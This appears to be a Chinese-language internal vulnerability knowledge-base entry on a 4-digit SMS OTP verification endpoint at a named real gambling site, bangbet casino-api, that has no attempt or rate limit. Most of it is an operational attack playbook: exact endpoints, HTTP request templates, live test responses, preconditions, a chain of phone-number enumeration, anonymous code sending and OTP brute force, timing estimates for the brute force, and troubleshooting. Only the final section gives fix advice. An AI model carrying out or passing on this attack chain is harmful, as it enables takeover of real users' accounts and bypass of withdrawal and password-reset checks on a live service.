# bangbet casino-api 短信验证码校验口：4 位 OTP 无尝试次数 / 频率限制

## 资产 / 指纹
- 校验入口：`https://casino-api.bangbet.com/api/center/checkCode`
- 发码入口：`https://casino-api.bangbet.com/api/payments/sms/code`（另有 `/api/payments/sms/voice/call`）
- 登录对照：`https://casino-api.bangbet.com/api/center/login`
- 响应信封：`{"result":<int>,"info":<str|null>,"data":<any>,"arrs":null,"success":<bool>}`（Spring 风格）
- 前端固定 `codeLength: 4` → OTP 空间 10^4

## 请求模板
```http
POST /api/center/checkCode HTTP/2
Host: casino-api.bangbet.com
Content-Type: application/json

{"account":"<国际格式手机号>","code":"<4位数字>","verityCodeType":1}
```

发码（建立有效 OTP 会话，匿名可打）：
```http
POST /api/payments/sms/code HTTP/2
Host: casino-api.bangbet.com
Content-Type: application/json

{"account":"<国际格式手机号>","sessionId":"","verityCodeType":1,"version":2,"codeLength":4,"did":"<任意UUID>","sourceDomain":"https://www.bangbet.com","h5Response":"","channel":"","platform":3}
```

## 实测响应
```
# ① 发码成功（data = 该号剩余冷却秒）
HTTP 200 {"result":1,"info":null,"data":"76","arrs":null,"success":true}

# ② 错误码被正常判定（进入真实校验分支）
POST /api/center/checkCode {"account":"254711122233","code":"0000","verityCodeType":1}
HTTP 200  91B
{"result":1004,"info":"Invalid verification code.","data":null,"arrs":null,"success":false}

# ③ 同一号码同一有效期连打 16 个不同错误码
#    0000/0111/0222/0333/0444/0555/0666/0777/0888/0999/9999/1234/5678/4321/0001/123456
→ 16/16 全部 HTTP 200 + 同体积 91B + result=1004
→ 无「尝试次数过多」、无 429、无账号锁定、无时延递增

# ④ 阴性对照：同一产品登录口
POST /api/center/login {"account":"254711122233","password":"<错密码>",...}
→ 第 4 次返回 {"result":1016,"info":"...10 minutes later..."}   ← 登录口有锁定
```

## 判据
| 现象 | 结论 |
|---|---|
| 错误码返回 `result=1004` + `Invalid verification code.` | 校验逻辑真实执行，该号存在有效 OTP 会话 |
| 连续 N 次（≥16）错码后仍返回 1004，无 429/无锁定/无时延递增 | **无尝试次数与频率控制，可穷举 10^4** |
| 出现 429 / 1016 / 「too many attempts」/ 强制 captcha | 已接入防护（或命中的是登录口而非校验口） |
| 发码返回 `result=1008` + "Please wait for a moment…" | 发码口按号冷却（58~100s），与校验口限速无关 |
| 登录口第 4 次错密码即 1016 | 防护不对称的直接证据：登录有锁、checkCode 无锁 |

## 前置条件
1. 匿名可达 `casino-api.bangbet.com`（HTTPS 443；执行机有系统代理须 `--noproxy '*'`）。
2. 已通过 `/api/payments/sms/code` 对目标号码成功触发过一次验证码（**无需知道码值**，见 kb `bangbet-casino-api-sms-code-no-recaptcha-no-iplimit`）。
3. 号码为国际格式（肯尼亚 254、加纳 256 等），`code` 为纯数字 4 位。
4. 无需登录 / Cookie / captcha token。

## 与同产品其它已验证面的关系
- `bangbet-casino-api-sms-code-no-recaptcha-no-iplimit`（kb id=1557）：发码口无服务端 reCAPTCHA、无按 IP 频控、按号冷却仅 58~100s → 提供"无限取码"能力，是本条的**前置放大器**。
- `bangbet-casino-api-center-checkusername-phone-enum-oracle`（kb id=1556）：`checkUsername`/`login`/`findPassword` 三处 1006/1005 oracle → 提供"真实会员号码清单"。
- 三者串起来：枚举真实号码 → 匿名发码 → 校验口高速穷举 10^4 → 注册 / 登录 / 找回密码的短信二次校验被短路。
- 登录口有 1016 十分钟锁定，所以走 `login+OTP` 组合时要算清尝试预算；纯 `checkCode` 路径不受登录锁定约束。

## 影响面
- 短信二次校验的完整性崩塌：任何以"手机号 + 4 位 OTP"为唯一强因子的流程（注册、改绑手机、找回密码、提现二次确认）都退化为 10^4 猜。
- 单号码 10~20 req/s 串行穷举约 8~17 分钟完成；OTP 有效期通常 5~10 分钟，需按 TTL 重发（受按号冷却约束）。
- 由于校验口无账号级计数，同一码可跨会话复用试错，不需要稳定 session。

## 失败 / 误判排查
- 全是 1004 但从无 1005/1006 类差异 → 该号没有有效 OTP 会话，先执行发码。
- 返回 1008 → 命中的是发码口的按号冷却，不是校验口限速。
- 参数校验错误 → `account` 非 254/256 国际格式，或 `code` 不是 4 位纯数字（传 6 位 123456 也返回 1004，说明不是长度硬校验）。
- body 体积突变 / 403 CF 页 → 走了系统代理，`--noproxy '*'` 直连重测。
- 判"已修复"的唯一依据：错码累计达到阈值后返回 429 / 尝试过多错误码 / 账号锁定 / 要求 captcha，而不是仍返回 1004。

## 修复建议（供报告用）
在 `/api/center/checkCode` 上加：按 account + IP + 设备(did) 三维失败计数（如 5 次/有效期、10 次/小时），超限即作废该 OTP 并要求重新发码 + 图形/滑块挑战；校验与发码共用同一风控计数器；失败响应加随机化时延；OTP 改为 6 位并把有效期压到 2~3 分钟。